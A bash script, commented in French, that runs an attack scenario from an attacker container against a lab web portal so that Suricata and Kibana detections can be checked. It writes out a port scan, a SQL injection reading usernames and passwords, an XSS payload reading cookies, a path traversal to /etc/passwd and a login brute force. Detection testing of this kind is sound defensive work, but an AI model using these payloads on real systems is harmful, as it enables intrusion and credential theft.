#!/usr/bin/env bash
# Scenario d'attaque lance depuis le poste "attaquant" sur Internet (203.0.113.66).
# Chaque etape doit etre detectee par Suricata et/ou l'application, puis visible dans Kibana.
set -u
ATT=clab-soc-attacker
TARGET=172.16.50.10
URL="http://$TARGET:8000"

run()  { docker exec "$ATT" "$@"; }
step() { echo; echo "=== $* ==="; }
code() { run curl -s -o /dev/null -w "HTTP %{http_code}\n" -m 5 "$@"; }

docker cp attacks/login.sh "$ATT":/tmp/login.sh >/dev/null

echo "Attente du portail..."
for _ in $(seq 1 30); do
  run curl -s -m 2 "$URL/health" >/dev/null 2>&1 && break
  sleep 2
done

step "1. Reconnaissance : ping et scan de ports"
run ping -c 2 -W 1 "$TARGET" || echo "Ping bloque par le pare-feu (attendu)"
run nmap -Pn -sS -T4 --top-ports 200 "$TARGET" || true

step "2. Outil d'attaque identifiable (User-Agent sqlmap)"
code -A "sqlmap/1.8.4#stable (https://sqlmap.org)" "$URL/recherche?q=test"

step "3. Injection SQL"
code --get --data-urlencode "q=1' UNION SELECT username,password FROM users--" "$URL/recherche"

step "4. Cross-Site Scripting (XSS)"
code --get --data-urlencode "q=<script>alert(document.cookie)</script>" "$URL/recherche"

step "5. Path traversal"
code --path-as-is "$URL/static/../../../../etc/passwd"

step "6. Force brute sur /login (15 essais)"
for i in $(seq 1 15); do
  echo "Essai $i : admin / motdepasse$i -> HTTP $(run sh /tmp/login.sh "$URL" admin "motdepasse$i")"
done

echo
echo "Scenario termine. Verifie : make test-detection, puis Kibana."
